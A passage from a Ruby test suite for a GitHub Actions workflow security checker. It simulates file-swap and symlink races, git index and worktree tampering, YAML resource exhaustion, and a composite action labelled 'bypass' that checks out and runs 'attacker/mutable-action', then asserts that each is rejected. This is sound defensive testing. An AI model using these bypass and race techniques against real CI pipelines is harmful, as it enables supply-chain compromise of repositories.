      victim = File.join(root, ".github/workflows/victim.yml")
      safe = File.join(root, "safe.yml")
      write_yaml(root, "safe.yml", base_workflow)
      write_yaml(root, ".github/workflows/victim.yml", EVIL_WORKFLOW)

      errors, triggered = check_with_trace(root, :read_yaml_file) do |event|
        next false unless event.binding.local_variable_get(:path) == Pathname(victim)

        File.rename(victim, File.join(root, "original.yml"))
        File.symlink(safe, victim)
        keep_open_descriptor_fingerprint_stable(event)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/victim.yml is a symlink"
      assert_error errors, ".github/workflows/victim.yml changed while it was read"
    end
  end

  def test_rejects_file_swap_after_read_when_opened_inode_is_unchanged
    Dir.mktmpdir("workflow-security-file-swap") do |root|
      victim = File.join(root, ".github/workflows/victim.yml")
      safe = File.join(root, "safe.yml")
      write_yaml(root, "safe.yml", base_workflow)
      write_yaml(root, ".github/workflows/victim.yml", EVIL_WORKFLOW)

      errors, triggered = check_with_trace(root, :read_yaml_file) do |event|
        next false unless event.binding.local_variable_get(:path) == Pathname(victim)

        File.rename(victim, File.join(root, "original.yml"))
        File.rename(safe, victim)
        keep_open_descriptor_fingerprint_stable(event)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/victim.yml changed while it was read"
    end
  end

  def test_rejects_in_place_changes_during_file_read
    Dir.mktmpdir("workflow-security-file-change") do |root|
      victim = File.join(root, ".github/workflows/victim.yml")
      write_yaml(root, ".github/workflows/victim.yml", EVIL_WORKFLOW)

      errors, triggered = check_with_trace(root, :read_yaml_file) do |event|
        next false unless event.binding.local_variable_get(:path) == Pathname(victim)

        File.binwrite(victim, base_workflow)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/victim.yml changed while it was read"
    end
  end

  def test_walks_pinned_directory_when_workflows_is_replaced
    Dir.mktmpdir("workflow-security-directory-swap") do |root|
      workflows = File.join(root, ".github/workflows")
      replacement = File.join(root, "replacement-workflows")
      write_yaml(root, ".github/workflows/evil.yml", EVIL_WORKFLOW)
      write_yaml(root, "replacement-workflows/safe.yml", base_workflow)

      errors, triggered = check_with_trace(root, :walk_directory) do |event|
        next false unless event.binding.local_variable_get(:directory) == Pathname(workflows)

        File.rename(workflows, File.join(root, "original-workflows"))
        File.rename(replacement, workflows)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/evil.yml changed or disappeared during scan"
      assert_error errors, ".github/workflows changed or was replaced during scan"
    end
  end

  def test_rejects_file_type_change_between_classification_and_open
    Dir.mktmpdir("workflow-security-type-race") do |root|
      victim = File.join(root, ".github/workflows/victim.yml")
      write_yaml(root, ".github/workflows/victim.yml", EVIL_WORKFLOW)

      errors, triggered = check_with_trace(root, :open_relative) do |event|
        next false unless event.binding.local_variable_get(:label) == ".github/workflows/victim.yml"

        File.rename(victim, File.join(root, "original.yml"))
        Dir.mkdir(victim)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/victim.yml changed or was replaced while it was opened"
    end
  end

  def test_rejects_workflow_disappearance_after_discovery
    Dir.mktmpdir("workflow-security-disappearance") do |root|
      victim = File.join(root, ".github/workflows/victim.yml")
      write_yaml(root, ".github/workflows/victim.yml", EVIL_WORKFLOW)

      errors, triggered = check_with_trace(root, :parse) do |event|
        next false unless event.binding.local_variable_get(:path) == Pathname(victim)

        File.unlink(victim)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/victim.yml uses pull_request_target"
      assert_error errors, ".github/workflows/victim.yml changed or disappeared during scan"
    end
  end

  def test_directory_permission_errors_fail_closed
    Dir.mktmpdir("workflow-security-directory-permissions") do |root|
      locked_directory = File.join(root, ".github", "locked")
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      write_yaml(root, ".github/locked/config.yml", "uses: actions/checkout@v4\n")
      File.chmod(0, locked_directory)

      assert_raises(Errno::EACCES) { WorkflowSecurityChecker.new(root).check }
    ensure
      File.chmod(0o700, locked_directory) if File.exist?(locked_directory)
    end
  end

  def test_file_permission_errors_fail_closed
    Dir.mktmpdir("workflow-security-file-permissions") do |root|
      locked_file = File.join(root, ".github/workflows/locked.yml")
      write_yaml(root, ".github/workflows/locked.yml", base_workflow)
      File.chmod(0, locked_file)

      assert_raises(Errno::EACCES) { WorkflowSecurityChecker.new(root).check }
    ensure
      File.chmod(0o600, locked_file) if File.exist?(locked_file)
    end
  end

  def test_accepts_an_ordinary_workflow_within_resource_limits
    assert_empty check(base_workflow)
  end

  def test_enforces_source_size_just_below_and_above_the_limit
    below = pad_source(base_workflow, WorkflowSecurityChecker::MAX_SOURCE_BYTES - 1)
    above = pad_source(base_workflow, WorkflowSecurityChecker::MAX_SOURCE_BYTES + 1)

    assert_empty check(below)
    assert_error check(above), "exceeds YAML source limit"
  end

  def test_enforces_scalar_size_just_below_and_above_the_limit
    below = workflow_with_scalar(WorkflowSecurityChecker::MAX_SCALAR_BYTES - 1)
    above = workflow_with_scalar(WorkflowSecurityChecker::MAX_SCALAR_BYTES + 1)

    assert_empty check(below)
    assert_error check(above), "scalar exceeds"
  end

  def test_enforces_node_count_just_below_and_above_the_limit
    below = workflow_with_node_count(WorkflowSecurityChecker::MAX_AST_NODES - 1)
    above = workflow_with_node_count(WorkflowSecurityChecker::MAX_AST_NODES + 1)

    assert_empty check(below)
    assert_error check(above), "AST exceeds"
  end

  def test_enforces_nesting_just_below_and_above_the_limit
    below = workflow_with_nesting(WorkflowSecurityChecker::MAX_NESTING - 1)
    above = workflow_with_nesting(WorkflowSecurityChecker::MAX_NESTING + 1)

    assert_empty check(below)
    assert_error check(above), "nesting exceeds"
  end

  def test_rejects_5000_nested_flow_mappings_without_exhausting_the_ruby_stack
    nested = "{ next: " * 4_999 + "{}" + " }" * 4_999

    assert_error check("#{base_workflow}nested: #{nested}\n"), "nesting exceeds"
  end

  def test_rejects_an_eight_mib_scalar_before_parsing
    scalar = "x" * (8 * 1024 * 1024)

    assert_error check("#{base_workflow}large: #{scalar}\n"), "exceeds YAML source limit"
  end

  def test_repository_check_accepts_a_clean_committed_checkout
    with_git_repository do |root|
      assert_empty RepositoryWorkflowSecurityChecker.new(root).check
    end
  end

  def test_repository_check_accepts_a_committed_self_repository_action
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_yaml(root, "actions/fixture/action.yml", <<~YAML)
        name: fixture
        description: fixture
        runs:
          using: node20
          main: index.js
      YAML
      write_yaml(root, "actions/fixture/index.js", "console.log('fixture')\n")
      git_commit(root)

      assert_empty RepositoryWorkflowSecurityChecker.new(root).check
    end
  end

  def test_repository_check_scans_committed_composite_action_steps
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_yaml(root, "actions/fixture/action.yml", <<~YAML)
        name: bypass
        description: fixture
        runs:
          using: composite
          steps:
            - uses: actions/checkout@#{SHA} # v4.4.0
              with:
                persist-credentials: false
                repository: attacker/mutable-action
                ref: main
                path: downloaded
            - uses: ./downloaded
      YAML
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, 'actions/fixture/action.yml:9 actions/checkout input "repository" is not allowed'
      assert_error errors, 'actions/fixture/action.yml:10 actions/checkout input "ref" is not allowed'
      assert_error errors, 'actions/fixture/action.yml:11 actions/checkout input "path" is not allowed'
      assert_error errors, "actions/fixture/action.yml:12 workspace-relative local actions are not allowed"
    end
  end

  def test_repository_check_recursively_validates_nested_self_repository_actions
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_yaml(root, "actions/fixture/action.yml", <<~YAML)
        name: parent
        description: fixture
        runs:
          using: composite
          steps:
            - uses: $/actions/child
      YAML
      write_yaml(root, "actions/child/index.js", "console.log('missing manifest')\n")
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "actions/fixture/action.yml:6 local action $/actions/child has no action.yml or action.yaml in the workflow commit"
    end
  end

  def test_repository_check_requires_exact_case_and_a_committed_action_directory
    with_git_repository(workflow: workflow_with_local_action("actions/fixture")) do |root|
      write_action_manifest(root, "actions/Fixture/action.yml")
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "local action $/actions/fixture does not exist in the workflow commit"
    end
  end

  def test_repository_check_rejects_generated_local_action_metadata
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_yaml(root, "actions/fixture/index.js", "console.log('fixture')\n")
      git_commit(root)
      write_action_manifest(root, "actions/fixture/action.yml")

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "local action $/actions/fixture has no action.yml or action.yaml in the workflow commit"
      assert_error errors, "worktree contains untracked files under local action $/actions/fixture"
    end
  end

  def test_repository_check_rejects_staged_local_action_metadata
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_action_manifest(root, "actions/fixture/action.yml")
      git_commit(root)
      write_action_manifest(root, "actions/fixture/action.yml", name: "staged")
      git(root, "add", "--", "actions/fixture/action.yml")

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "Git index differs from HEAD under local action $/actions/fixture"
    end
  end

  def test_repository_check_rejects_modified_local_action_metadata
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_action_manifest(root, "actions/fixture/action.yml")
      git_commit(root)
      write_action_manifest(root, "actions/fixture/action.yml", name: "changed")

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "worktree differs from the Git index under local action $/actions/fixture"
    end
  end

  def test_repository_check_rejects_local_action_symlinks
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_action_manifest(root, "target-action.yml")
      FileUtils.mkdir_p(File.join(root, "actions/fixture"))
      File.symlink("../../target-action.yml", File.join(root, "actions/fixture/action.yml"))
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "local action $/actions/fixture contains symlink"
      assert_error errors, "local action manifest \"actions/fixture/action.yml\" is not a regular file"
    end
  end

  def test_repository_check_rejects_nested_repositories_in_local_actions
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_action_manifest(root, "actions/fixture/action.yml")
      git_commit(root)
      nested_head = git(root, "rev-parse", "HEAD").strip
      git(root, "update-index", "--add", "--cacheinfo", "160000,#{nested_head},actions/fixture/vendor")
      git(root, "commit", "--quiet", "-m", "add nested repository")

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "local action $/actions/fixture contains nested repository"
    end
  end

  def test_repository_check_rejects_ambiguous_local_action_manifests
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_action_manifest(root, "actions/fixture/action.yml")
      write_action_manifest(root, "actions/fixture/action.yaml")
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "local action $/actions/fixture has both action.yml and action.yaml"
    end
  end

  def test_repository_check_rejects_risky_worktree_with_safe_head_and_index
    with_git_repository do |root|
      write_yaml(root, ".github/workflows/fixture.yml", EVIL_WORKFLOW)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "worktree differs from the Git index under .github"
      assert_error errors, "uses pull_request_target"
    end
  end

  def test_repository_check_rejects_safe_worktree_with_risky_index
    with_git_repository do |root|
      write_yaml(root, ".github/workflows/fixture.yml", EVIL_WORKFLOW)
      git(root, "add", "--", ".github/workflows/fixture.yml")
      write_yaml(root, ".github/workflows/fixture.yml", base_workflow)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "Git index differs from HEAD under .github"
      assert_error errors, "worktree differs from the Git index under .github"
    end
  end

  def test_repository_check_reads_risky_head_after_attacker_rewrites_worktree_safe
    with_git_repository(workflow: EVIL_WORKFLOW) do |root|
      write_yaml(root, ".github/workflows/fixture.yml", base_workflow)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, ".github/workflows/fixture.yml uses pull_request_target"
      assert_error errors, "worktree differs from the Git index under .github"
    end
  end

  def test_repository_check_rejects_untracked_hidden_workflow_with_unusual_name
    with_git_repository do |root|
      write_yaml(root, ".github/workflows/.hidden\nname.yml", base_workflow)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "worktree contains untracked files under .github"
    end
  end

  def test_repository_check_rejects_deleted_workflow
    with_git_repository do |root|
      File.unlink(File.join(root, ".github/workflows/fixture.yml"))

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "worktree differs from the Git index under .github"
      assert_error errors, ".github/workflows contains no workflow files"
    end
  end

  def test_repository_check_rejects_committed_symlink
    with_git_repository do |root|
      write_yaml(root, "outside.yml", base_workflow)
      File.symlink("../../outside.yml", File.join(root, ".github/workflows/linked.yml"))
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, ".github/workflows/linked.yml\" has unsupported Git mode 120000"
      assert_error errors, ".github/workflows/linked.yml is a symlink"
    end
  end

  def test_repository_check_rejects_committed_gitlink
    with_git_repository do |root|
      head = git(root, "rev-parse", "HEAD").strip
      git(root, "update-index", "--add", "--cacheinfo", "160000,#{head},.github/vendor")
      git(root, "commit", "--quiet", "-m", "add gitlink")

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, ".github/vendor\" has unsupported Git mode 160000 and type commit"
    end
  end

  def test_repository_check_rejects_sparse_checkout
    with_git_repository do |root|
      git(root, "config", "core.sparseCheckout", "true")

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "sparse checkout is not supported"
    end
  end

  def test_repository_check_ignores_alternate_index_environment
    with_git_repository do |root|
      alternate_index = File.join(root, "safe-index")
      FileUtils.cp(File.join(root, ".git/index"), alternate_index)
      write_yaml(root, ".github/workflows/fixture.yml", EVIL_WORKFLOW)
      git(root, "add", "--", ".github/workflows/fixture.yml")
      write_yaml(root, ".github/workflows/fixture.yml", base_workflow)

      original_index = ENV["GIT_INDEX_FILE"]
      ENV["GIT_INDEX_FILE"] = alternate_index
      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "Git index differs from HEAD under .github"
    ensure
      ENV["GIT_INDEX_FILE"] = original_index
    end
  end

  def test_repository_check_rejects_repository_root_replacement
    with_git_repository do |root|
      moved = "#{root}-moved"
      checker = RepositoryWorkflowSecurityChecker.new(root)
      trace = TracePoint.new(:call) do |event|
        next unless event.defined_class == RepositoryWorkflowSecurityChecker
        next unless event.method_id == :committed_yaml_sources

        trace.disable
        File.rename(root, moved)
        Dir.mkdir(root)
      end

      errors = trace.enable { checker.check }

      assert_error errors, "repository root changed or was replaced"
    ensure
      trace&.disable
      FileUtils.rm_rf(root) if File.exist?(root)
      File.rename(moved, root) if moved && File.exist?(moved)
    end
  end

  def test_ci_runs_immutable_workflow_check_before_pr_controlled_tests
    ci = File.read(File.join(__dir__, "..", ".github/workflows/ci.yml"))
    workflow_security = ci[/^  workflow-security:\n(.*?)(?=^  [a-zA-Z0-9_-]+:|\z)/m, 1]
    refute_nil workflow_security

    run_steps = workflow_security.scan(/^      - run: (.+)$/).flatten
    assert_equal "./scripts/check-github-actions.sh", run_steps.first
    assert_equal "ruby scripts/test-check-github-actions.rb", run_steps.fetch(1)
  end

  private

  def workflow_with_run(runs_on: "ubuntu-latest", workflow_lines: [], job_lines: [], step_lines: [], run: "ruby scripts/test-check-github-actions.rb")
    lines = [
      "name: run context",
      "on: push",
      "permissions: { contents: read }",
      *workflow_lines,
      "jobs:",
      "  test:",
      "    runs-on: #{runs_on}",
      *job_lines.map { |line| "    #{line}" },
      "    steps:",
      "      - run: #{run}",
      *step_lines.map { |line| "        #{line}" }
    ]
    "#{lines.join("\n")}\n"
  end

  def base_workflow(on: "push", permissions: "{ contents: read }")
    <<~YAML
      name: fixture
      on: #{on}
      permissions: #{permissions}
      jobs: {}
    YAML
  end

  def workflow_with_local_action(path = "actions/fixture")
    <<~YAML
      name: local action
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: $/#{path}
    YAML
  end

  def write_action_manifest(root, relative_path, name: "fixture")
    write_yaml(root, relative_path, <<~YAML)
      name: #{name}
      description: fixture
      runs:
        using: composite
        steps:
          - run: echo fixture
            shell: bash
    YAML
  end

  def check(workflow)
    check_tree { |root| write_yaml(root, ".github/workflows/fixture.yml", workflow) }
  end

  def check_tree
    Dir.mktmpdir("workflow-security-test") do |root|
      yield root
      return WorkflowSecurityChecker.new(root).check
    end
  end

  def with_git_repository(workflow: base_workflow)
    Dir.mktmpdir("workflow-security-repository") do |root|
      git(root, "init", "--quiet")
      write_yaml(root, ".github/workflows/fixture.yml", workflow)
      git_commit(root)
      yield root
    end
  end

  def git_commit(root)
    git(root, "add", "--all")
    git(root, "commit", "--quiet", "-m", "fixture")
  end

  def git(root, *arguments)
    stdout, stderr, status = Open3.capture3(
      { "LC_ALL" => "C", "PATH" => "/usr/bin:/bin" },
      RepositoryWorkflowSecurityChecker::GIT,
      "-C", root,
      "-c", "core.hooksPath=/dev/null",
      "-c", "user.name=Workflow Security Test",
      "-c", "user.email=workflow-security@example.invalid",
      *arguments,
      unsetenv_others: true,
      binmode: true
    )
    raise "git #{arguments.join(' ')} failed: #{stderr}" unless status.success?

    stdout
  end

  def check_with_trace(root, method_name)
    triggered = false
    trace = nil
    trace = TracePoint.new(:call) do |event|
      next unless event.defined_class == WorkflowSecurityChecker && event.method_id == method_name
      next if triggered

      trace.disable { triggered = yield event }
    end

    errors = trace.enable { WorkflowSecurityChecker.new(root).check }
    [errors, triggered]
  ensure
    trace&.disable
  end

  # Linux filesystems need not update an opened inode's fingerprint when its
  # directory entry is renamed. Model that behavior on every test platform.
  def keep_open_descriptor_fingerprint_stable(event)
    io = event.binding.local_variable_get(:io)
    opened = event.binding.local_variable_get(:opened)
    io.define_singleton_method(:stat) { opened }
  end

  def write_yaml(root, relative_path, contents)
    path = File.join(root, relative_path)
    FileUtils.mkdir_p(File.dirname(path))
    File.write(path, contents)
  end
  def pad_source(workflow, bytes)
    padding = bytes - workflow.bytesize
    raise "fixture is too large" if padding < 2

    workflow + "#" + ("x" * (padding - 2)) + "\n"
  end

  def workflow_with_scalar(bytes)
    "#{base_workflow}metadata: #{"x" * bytes}\n"
  end

  def workflow_with_node_count(target)
    prefix = "#{base_workflow}many: ["
    baseline = ast_node_count("#{prefix}]\n")
    source = "#{prefix}#{(["null"] * (target - baseline)).join(",")}]\n"
    raise "node fixture has #{ast_node_count(source)} nodes, expected #{target}" unless ast_node_count(source) == target

    source
  end

  def workflow_with_nesting(target)
    # The workflow root is the first collection; the nested sequence supplies the rest.
    sequence_depth = target - 1
    "#{base_workflow}nested: #{"[" * sequence_depth}null#{"]" * sequence_depth}\n"
  end

  def ast_node_count(source)
    count = 0
    stack = [Psych.parse_stream(source)]
    until stack.empty?
      node = stack.pop
      count += 1
      children = node.respond_to?(:children) ? node.children : nil
      children.each { |child| stack << child } if children
    end
    count
  end

  def scan_command(command)
    RunCommandScanner.new(WorkflowSecurityChecker::SHA_256_IMAGE).scan(command)
  end

  def assert_scan_error(command, message)
    errors = scan_command(command)
    assert errors.any? { |error| error.include?(message) }, "expected #{message.inspect} for #{command.inspect}, got:\n#{errors.join("\n")}"
  end

  def assert_error(errors, message)
    assert errors.any? { |error| error.include?(message) }, "expected #{message.inspect} in:\n#{errors.join("\n")}"
  end
end
